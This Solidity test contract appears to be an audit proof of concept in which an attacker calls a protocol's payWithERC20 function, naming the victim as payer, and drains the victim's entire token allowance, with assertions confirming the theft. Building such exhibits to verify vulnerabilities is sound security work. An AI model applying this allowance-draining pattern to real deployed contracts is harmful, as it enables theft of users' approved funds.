// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_442_L09_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function _setupVictim() private {
        victim = address(0xB0B);
        attacker = address(0xBAD);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupVictim();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 amount = 1000e18;

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
